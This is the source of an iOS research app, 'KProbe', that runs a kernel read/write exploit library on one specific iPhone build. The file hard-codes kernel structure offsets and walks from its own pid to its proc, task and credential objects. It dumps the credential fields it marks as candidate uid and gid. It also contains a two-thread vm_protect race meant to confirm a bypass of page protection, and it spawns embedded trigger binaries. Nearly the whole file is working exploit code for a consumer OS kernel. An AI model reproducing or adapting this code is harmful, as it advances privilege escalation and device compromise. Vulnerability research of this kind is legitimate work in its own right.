#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <mach/vm_region.h>
#import <mach-o/loader.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <pthread.h>
#import <signal.h>
#import <setjmp.h>
#import <unistd.h>
#import <spawn.h>
#import <sys/wait.h>
#import <fcntl.h>
#import <stdlib.h>
#import <errno.h>
#import "krw/krw.h"
#import "krw/target_profile.h"
#import "taskwalk.h"

// 1 = init -> info -> kread32(kernelBase) -> deinit only.
// 0 = also run the ids/map dump and the SPTM race test.
#define KP_MINIMAL 1

// 1 = run the read-only, throttled task sampler right after the KRW sanity read.
#define KP_TASKWALK 1

// iOS 16.5 SDK cannot include <mach/mach_vm.h> (it #errors), same as F1OOB-PoC/main.m.
extern kern_return_t mach_vm_allocate(vm_map_t target, mach_vm_address_t *address,
                                      mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(vm_map_t target, mach_vm_address_t address,
                                        mach_vm_size_t size);
extern kern_return_t mach_vm_protect(vm_map_t target_task, mach_vm_address_t address,
                                     mach_vm_size_t size, boolean_t set_maximum,
                                     vm_prot_t new_protection);
extern kern_return_t mach_vm_write(vm_map_t target_task, mach_vm_address_t address,
                                   vm_offset_t data, mach_msg_type_number_t dataCnt);
extern kern_return_t mach_vm_region(vm_map_t target_task, mach_vm_address_t *address,
                                    mach_vm_size_t *size, vm_region_flavor_t flavor,
                                    vm_region_info_t info,
                                    mach_msg_type_number_t *infoCnt,
                                    mach_port_t *object_name);

static NSMutableString *gLog;
static NSString *gLogPath;

static void L(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    [gLog appendString:s]; [gLog appendString:@"\n"];
    [gLog writeToFile:gLogPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
    NSLog(@"[KP] %@", s);
}

static uint64_t kread64(uint64_t addr) {
    uint64_t v = 0;
    int st = krw_kreadbuf(addr, &v, 8);
    if (st != KRWStatusOK)
        L(@"[KP] kread64(0x%llx) failed st=%d err=%@", addr, st, krw_last_error());
    return v;
}
static uint32_t kread32(uint64_t addr) {
    uint32_t v = 0;
    int st = krw_kreadbuf(addr, &v, 4);
    if (st != KRWStatusOK)
        L(@"[KP] kread32(0x%llx) failed st=%d err=%@", addr, st, krw_last_error());
    return v;
}

// ---------------- iPhone14,2 24B119 (kernelcache sha256 eca347bf...5561) ----------------
// task->map = 0x28 (ptrauth-signed pointer; 0x3c8 is task_proc_ro)
// proc->p_proc_ro = 0x18 ; proc_ro->pr_task = 0x08 ; proc_ro->p_ucred = 0x30
// proc->p_pid = 0x60
#define KP_TASK_MAP_OFF       0x28ULL
#define KP_TASK_PROC_RO_OFF   0x3c8ULL
#define KP_PROC_PROC_RO_OFF   0x18ULL
#define KP_PROC_RO_TASK_OFF   0x08ULL
#define KP_PROC_RO_UCRED_OFF  0x30ULL
#define KP_PROC_PID_OFF       0x60ULL
#define KP_SOCKET_PID_HASH_DESCRIPTOR 0xfffffff00adf42d8ULL

#define KP_MAP_HDR_LINKS_OFF  0x00ULL
#define KP_VME_NEXT_OFF       0x08ULL
#define KP_VME_START_OFF      0x10ULL
#define KP_VME_END_OFF        0x18ULL
#define KP_VME_OBJECT_OFF     0x28ULL

static BOOL kp_is_kptr(uint64_t v) { return v >= 0xfffffff000000000ULL; }

static uint32_t kp_pid_hash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= 0x7feb352dU;
    pid ^= pid >> 15;
    pid *= 0x846ca68bU;
    pid ^= pid >> 16;
    return pid;
}

typedef struct {
    uint64_t proc;
    uint64_t proc_ro;
    uint64_t task;
} kp_ids_t;

static kp_ids_t ktask_from_pid(uint64_t slide) {
    kp_ids_t ids = {0, 0, 0};
    uint64_t desc = kread64(KP_SOCKET_PID_HASH_DESCRIPTOR + slide);
    if (!desc) return ids;
    unsigned shift = (unsigned)((desc >> 48) & 0xff);
    if (shift < 32 || shift > 63) { L(@"[KP] pid-hash shift invalid %u", shift); return ids; }
    uint64_t mask = UINT64_MAX >> shift;
    uint64_t hashTable = desc | 0x00ff000000000000ULL;
    uint64_t index = kp_pid_hash((uint32_t)getpid()) & mask;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0 || index + 5 > mask) {
        L(@"[KP] pid hash geometry invalid mask=0x%llx index=0x%llx", mask, index);
        return ids;
    }
    uint64_t link = kread64(hashTable + index * 8);
    uint64_t proc = 0;
    for (unsigned depth = 0; depth < 16 && link; depth++) {
        uint64_t pidWord = 0;
        if (krw_kreadbuf(link - 0x40, &pidWord, 4) != KRWStatusOK) break;
        if ((uint32_t)pidWord == (uint32_t)getpid()) { proc = link - 0xa0; break; }
        uint64_t next = 0;
        if (krw_kreadbuf(link, &next, 8) != KRWStatusOK) break;
        link = next;
    }
    if (!proc) { L(@"[KP] pid %d absent from its hash bucket", getpid()); return ids; }
    ids.proc = proc;
    ids.proc_ro = kread64(proc + KP_PROC_PROC_RO_OFF);
    ids.task = kread64(ids.proc_ro + KP_PROC_RO_TASK_OFF);
    L(@"[KP] pid=%d proc=0x%llx proc_ro=0x%llx task=0x%llx", getpid(), proc, ids.proc_ro, ids.task);
    return ids;
}

// ---- (1) validate re-derived offsets on the live proc/task/ucred objects ----
static void kp_validate_ids(kp_ids_t ids) {
    if (!ids.proc || !ids.proc_ro || !ids.task) {
        L(@"[KP] validate: ids incomplete");
        return;
    }
    uint32_t pid = kread32(ids.proc + KP_PROC_PID_OFF);
    L(@"[KP] validate: proc+0x%llx p_pid=%u expect=%d -> %s",
      (unsigned long long)KP_PROC_PID_OFF, pid, getpid(),
      pid == (uint32_t)getpid() ? @"OK" : @"MISMATCH");

    uint64_t backref = kread64(ids.task + KP_TASK_PROC_RO_OFF);
    L(@"[KP] validate: task+0x3c8 (task_proc_ro)=0x%llx proc_ro=0x%llx -> %s",
      backref, ids.proc_ro, backref == ids.proc_ro ? @"OK" : @"MISMATCH");

    L(@"[KP] validate: task=0x%llx in-kernel-range=%s", ids.task,
      kp_is_kptr(ids.task) ? @"YES" : @"NO");

    uint64_t ucred = kread64(ids.proc_ro + KP_PROC_RO_UCRED_OFF);
    L(@"[KP] validate: proc_ro+0x30 p_ucred=0x%llx", ucred);
    if (kp_is_kptr(ucred)) {
        for (int i = 0; i < 0x40; i += 8)
            L(@"[KP]   ucred+0x%02x = 0x%016llx", i, (unsigned long long)kread64(ucred + i));
        L(@"[KP]   ucred+0x18 w32=0x%x (candidate cr_uid)", kread32(ucred + 0x18));
        L(@"[KP]   ucred+0x1c w32=0x%x (candidate cr_gid)", kread32(ucred + 0x1c));
    }
}

// ---- (2) SPTM race reproducibility (asuka4scape: two-thread vm_protect race) ----
#define KP_PAGE 0x4000ULL
#define KP_RACE_ATTEMPTS 4000

typedef struct {
    uint64_t page;
    volatile int running;
    int core;
} kp_race_ctx_t;

static void kp_pin_core(int core) {
    thread_affinity_policy_data_t policy = { core + 1 };
    thread_policy_set(mach_thread_self(), THREAD_AFFINITY_POLICY,
                      (thread_policy_t)&policy, 1);
}
static void *kp_race_ro_thread(void *arg) {
    kp_race_ctx_t *c = (kp_race_ctx_t *)arg;
    kp_pin_core(c->core);
    while (c->running) {
        mach_vm_protect(mach_task_self(), c->page, KP_PAGE, false, VM_PROT_READ);
    }
    return NULL;
}
static void *kp_race_rw_thread(void *arg) {
    kp_race_ctx_t *c = (kp_race_ctx_t *)arg;
    kp_pin_core(c->core);
    while (c->running) {
        mach_vm_protect(mach_task_self(), c->page, KP_PAGE, false,
                        VM_PROT_READ | VM_PROT_WRITE);
    }
    return NULL;
}

static sigjmp_buf g_kp_jmp;
static volatile int g_kp_jmp_active = 0;
static void kp_sig_handler(int sig) {
    if (g_kp_jmp_active) { siglongjmp(g_kp_jmp, 1); }
}

static void kp_sptm_race_test(void) {
    L(@"[KP] ---- SPTM race test (vm_protect RO/RW, 2 threads, %d attempts) ----", KP_RACE_ATTEMPTS);
    mach_vm_address_t page = 0;
    if (mach_vm_allocate(mach_task_self(), &page, KP_PAGE, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
        L(@"[KP] race: alloc failed");
        return;
    }
    mach_vm_protect(mach_task_self(), page, KP_PAGE, true, VM_PROT_READ | VM_PROT_WRITE);
    memset((void *)page, 0, KP_PAGE);
    mach_vm_protect(mach_task_self(), page, KP_PAGE, false, VM_PROT_READ);

    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = kp_sig_handler;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGBUS, &sa, NULL);
    sigaction(SIGSEGV, &sa, NULL);

    kp_race_ctx_t a = { page, 1, 0 }, b = { page, 1, 1 };
    pthread_t ta, tb;
    pthread_create(&ta, NULL, kp_race_ro_thread, &a);
    pthread_create(&tb, NULL, kp_race_rw_thread, &b);

    int successes = 0, raceSuccess = 0, faults = 0, roTries = 0, skipped = 0;
    uint32_t val = 0xDEADBEEF;
    for (int i = 0; i < KP_RACE_ATTEMPTS; i++) {
        mach_vm_address_t qa = page; mach_vm_size_t qsz = 0;
        vm_region_basic_info_data_64_t info;
        mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
        mach_port_t obj = MACH_PORT_NULL;
        if (mach_vm_region(mach_task_self(), &qa, &qsz, VM_REGION_BASIC_INFO_64,
                           (vm_region_info_t)&info, &cnt, &obj) != KERN_SUCCESS) break;
        if (obj) mach_port_deallocate(mach_task_self(), obj);
        if (info.protection & VM_PROT_WRITE) { skipped++; continue; }
        roTries++;
        if (sigsetjmp(g_kp_jmp, 1) == 0) {
            g_kp_jmp_active = 1;
            kern_return_t kr = mach_vm_write(mach_task_self(), page, (pointer_t)&val, 4);
            g_kp_jmp_active = 0;
            if (kr == KERN_SUCCESS) {
                successes++;
                mach_vm_address_t qa2 = page; mach_vm_size_t qsz2 = 0;
                vm_region_basic_info_data_64_t info2;
                mach_msg_type_number_t cnt2 = VM_REGION_BASIC_INFO_COUNT_64;
                mach_port_t obj2 = MACH_PORT_NULL;
                if (mach_vm_region(mach_task_self(), &qa2, &qsz2, VM_REGION_BASIC_INFO_64,
                                   (vm_region_info_t)&info2, &cnt2, &obj2) == KERN_SUCCESS) {
                    if (obj2) mach_port_deallocate(mach_task_self(), obj2);
                    if (!(info2.protection & VM_PROT_WRITE)) raceSuccess++;
                }
            }
        } else {
            faults++;
        }
    }
    a.running = 0; b.running = 0;
    pthread_join(ta, NULL); pthread_join(tb, NULL);
    mach_vm_protect(mach_task_self(), page, KP_PAGE, true, VM_PROT_READ | VM_PROT_WRITE);
    mach_vm_deallocate(mach_task_self(), page, KP_PAGE);
    L(@"[KP] race: roTries=%d vm_write_successes=%d race_confirmed=%d faults=%d skipped_writable=%d",
      roTries, successes, raceSuccess, faults, skipped);
    L(@"[KP] race: %s", raceSuccess > 0 ? @"SPTM race CONFIRMED (RO before+after)" : @"SPTM race NOT confirmed");
}

static void kprobe_run(void) {
    L(@"=== KProbe start ===");
    struct utsname un;
    uname(&un);
    char build[64] = {0};
    size_t len = sizeof(build);
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0) build[0] = 0;
    const KRWTargetProfile *p = KRWTargetProfileFind(@(un.machine), @(build));
    L(@"[KP] machine=%s build=%s profile=%@", un.machine, build,
      p ? KRWTargetProfileName(p) : @"<none>");
    if (p) {
        L(@"[KP] profile subtype=%u read=%s write=%s exact=%s zero=%s",
          p->hwxCPUSubtype, p->readTemplate, p->writeTemplate,
          p->exactWriteTemplate, p->zeroTemplate);
        L(@"[KP] profile staticBase=0x%llx textExec=0x%llx caps=0x%llx",
          (unsigned long long)p->staticKernelBase,
          (unsigned long long)p->textExecBase,
          (unsigned long long)p->capabilities);
    }

    krw_log_block_t logger = ^(NSString *line) { L(@"[KRW] %@", line); };
    if (krw_init(logger) != KRWStatusOK) {
        L(@"[KP] krw_init failed: %@", krw_last_error());
        L(@"=== KProbe aborted ===");
        return;
    }
    KRWInfo info = krw_info();
    L(@"[KP] base=0x%llx slide=0x%llx", info.kernelBase, info.kernelSlide);

    uint32_t magic = 0;
    int rc = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic));
    L(@"[KP] kread32(kernelBase) rc=%d magic=0x%08x expect=0x%08x -> %@",
      rc, magic, (uint32_t)MH_MAGIC_64,
      (rc == KRWStatusOK && magic == (uint32_t)MH_MAGIC_64) ? @"OK" : @"MISMATCH");

#if KP_TASKWALK
    L(@"[KP] ---- read-only task walk probe ----");
    int twr = tw_run(info.kernelSlide, ^(NSString *line) { L(@"[TW] %@", line); });
    L(@"[KP] task walk probe rc=%d", twr);
#endif

#if !KP_MINIMAL
    kp_ids_t ids = ktask_from_pid(info.kernelSlide);
    kp_validate_ids(ids);

    if (ids.task) {
        uint64_t map = kread64(ids.task + KP_TASK_MAP_OFF);
        L(@"[KP] task=0x%llx map=0x%llx", ids.task, map);
        if (kp_is_kptr(map)) {
            L(@"[KP] map header dump:");
            for (int i = 0; i < 0x40; i += 8)
                L(@"[KP]   map+0x%02x = 0x%016llx", i,
                  (unsigned long long)kread64(map + i));
        }
    } else {
        L(@"[KP] task_t not resolved");
        L(@"[KP] sanity read kernelBase: 0x%016llx",
          (unsigned long long)kread64(info.kernelBase));
    }

    kp_sptm_race_test();
#else
    L(@"[KP] minimal path: ids/map/race skipped");
#endif

    int d = krw_deinit();
    L(@"[KP] deinit rc=%d %@", d, krw_last_error());
    L(@"=== KProbe done ===");
}

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@property (nonatomic, strong) UIWindow *window;
@property (nonatomic, strong) UITextView *tv;
- (void)runEmbeddedTrigger:(NSString *)name;
@end

@implementation AppDelegate
- (BOOL)application:(UIApplication *)app didFinishLaunchingWithOptions:(NSDictionary *)opts {
    gLog = [NSMutableString new];
    NSString *docs = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    NSString *dir = [docs stringByAppendingPathComponent:@"KProbe"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                              withIntermediateDirectories:YES attributes:nil error:nil];
    gLogPath = [dir stringByAppendingPathComponent:@"latest.log"];
    [gLog writeToFile:gLogPath atomically:YES encoding:NSUTF8StringEncoding error:nil];

    self.window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    UIViewController *vc = [UIViewController new];
    self.tv = [[UITextView alloc] initWithFrame:vc.view.bounds];
    self.tv.editable = NO;
    self.tv.selectable = YES;
    self.tv.autoresizingMask = UIViewAutoresizingFlexibleWidth |
                               UIViewAutoresizingFlexibleHeight;
    self.tv.font = [UIFont monospacedSystemFontOfSize:10 weight:UIFontWeightRegular];
    [vc.view addSubview:self.tv];
    // Sideloaded/signed installs cannot expose the app container to Filza.
    // A Copy Log button exports the full transcript through the pasteboard,
    // and every L() line is also emitted via NSLog for USB device consoles.
    vc.navigationItem.rightBarButtonItem =
        [[UIBarButtonItem alloc] initWithTitle:@"Copy Log"
                                         style:UIBarButtonItemStylePlain
                                        target:self
                                        action:@selector(copyLog)];
    UIBarButtonItem *triggerItem =
        [[UIBarButtonItem alloc] initWithTitle:@"Trigger"
                                         style:UIBarButtonItemStylePlain
                                        target:self
                                        action:@selector(runTrigger)];
    UIBarButtonItem *baselineItem =
        [[UIBarButtonItem alloc] initWithTitle:@"Baseline"
                                         style:UIBarButtonItemStylePlain
                                        target:self
                                        action:@selector(runBaseline)];
    vc.navigationItem.leftBarButtonItems = @[triggerItem, baselineItem];
    UINavigationController *nav =
        [[UINavigationController alloc] initWithRootViewController:vc];
    self.window.rootViewController = nav;
    [self.window makeKeyAndVisible];

    // Live tail: mirror the on-disk log into the text view while kprobe_run()
    // is still executing.  L() rewrites gLogPath atomically on every line, so
    // the main thread can read the file instead of sharing gLog across threads.
    __weak AppDelegate *weakSelf = self;
    [NSTimer scheduledTimerWithTimeInterval:0.5 repeats:YES block:^(NSTimer *timer) {
        AppDelegate *strongSelf = weakSelf;
        if (!strongSelf) { [timer invalidate]; return; }
        NSString *text = [NSString stringWithContentsOfFile:gLogPath
                                                   encoding:NSUTF8StringEncoding
                                                      error:nil];
        if (text.length == 0 || [text isEqualToString:strongSelf.tv.text]) return;
        strongSelf.tv.text = text;
        [strongSelf.tv scrollRangeToVisible:NSMakeRange(text.length - 1, 1)];
    }];

    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.5 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            @autoreleasepool { kprobe_run(); }
            dispatch_async(dispatch_get_main_queue(), ^{
                self.tv.text = [gLog copy];
                if (self.tv.text.length > 0)
                    [self.tv scrollRangeToVisible:NSMakeRange(self.tv.text.length - 1, 1)];
            });
        });
    });
    return YES;
}

- (void)runTrigger {
    [self runEmbeddedTrigger:@"trigger_v2"];
}

- (void)runBaseline {
    [self runEmbeddedTrigger:@"trigger_v2_baseline"];
}

- (void)runEmbeddedTrigger:(NSString *)name {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            NSString *exe = [[NSBundle mainBundle] pathForResource:name ofType:nil];
            if (!exe) {
                L(@"[TRIG] missing embedded binary %@", name);
                return;
            }
            NSString *dir = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents/KProbe"];
            NSString *cfg = [dir stringByAppendingPathComponent:@"trigger.cfg"];
            long iters = 200000;
            NSString *cfgText = [NSString stringWithContentsOfFile:cfg
                                                         encoding:NSUTF8StringEncoding
                                                            error:nil];
            for (NSString *raw in [cfgText componentsSeparatedByCharactersInSet:
                                   [NSCharacterSet newlineCharacterSet]]) {
                NSString *line = [raw stringByTrimmingCharactersInSet:
                                  [NSCharacterSet whitespaceCharacterSet]];
                if ([line hasPrefix:@"iters="]) {
                    long v = strtol([line substringFromIndex:6].UTF8String, NULL, 10);
                    if (v > 0) iters = v;
                }
            }
            NSString *outPath = [dir stringByAppendingPathComponent:
                                 [NSString stringWithFormat:@"%@.out", name]];
            [[NSFileManager defaultManager] removeItemAtPath:outPath error:nil];
            char itersBuf[32];
            snprintf(itersBuf, sizeof itersBuf, "%ld", iters);
            const char *argv[] = {
                exe.fileSystemRepresentation, itersBuf, NULL
            };
            posix_spawn_file_actions_t fa;
            posix_spawn_file_actions_init(&fa);
            posix_spawn_file_actions_addopen(&fa, STDOUT_FILENO,
                outPath.fileSystemRepresentation,
                O_WRONLY | O_CREAT | O_TRUNC, 0644);
            posix_spawn_file_actions_adddup2(&fa, STDOUT_FILENO, STDERR_FILENO);
            pid_t pid = 0;
            extern char **environ;
            L(@"[TRIG] spawn %@ iters=%ld", name, iters);
            int rc = posix_spawn(&pid, exe.fileSystemRepresentation, &fa,
                                 NULL, (char *const *)argv, environ);
            posix_spawn_file_actions_destroy(&fa);
            if (rc != 0) {
                L(@"[TRIG] posix_spawn failed rc=%d (%s). Re-sign the IPA so the embedded helper is valid.",
                  rc, strerror(rc));
                return;
            }
            int status = 0;
            while (waitpid(pid, &status, 0) < 0 && errno == EINTR) {}
            NSString *out = [NSString stringWithContentsOfFile:outPath
                                                      encoding:NSUTF8StringEncoding
                                                         error:nil] ?: @"";
            for (NSString *line in [out componentsSeparatedByCharactersInSet:
                                    [NSCharacterSet newlineCharacterSet]]) {
                if (line.length) L(@"[TRIG] %@", line);
            }
            L(@"[TRIG] %@ finished wait_status=0x%x exited=%d signal=%d",
              name, (unsigned)status, WIFEXITED(status) ? WEXITSTATUS(status) : -1,
              WIFSIGNALED(status) ? WTERMSIG(status) : 0);
        }
    });
}

- (void)copyLog {
    NSString *text = [NSString stringWithContentsOfFile:gLogPath
                                               encoding:NSUTF8StringEncoding
                                                  error:nil] ?: [gLog copy] ?: @"";
    [UIPasteboard generalPasteboard].string = text;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"Log Copied"
                         message:[NSString stringWithFormat:@"%lu bytes on clipboard",
                                  (unsigned long)text.length]
                  preferredStyle:UIAlertControllerStyleAlert];
    [alert addAction:[UIAlertAction actionWithTitle:@"OK"
                                           style:UIAlertActionStyleDefault
                                         handler:nil]];
    [self.window.rootViewController presentViewController:alert
                                                 animated:YES
                                               completion:nil];
}
@end

int main(int argc, char **argv) {
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil, NSStringFromClass([AppDelegate class]));
    }
}
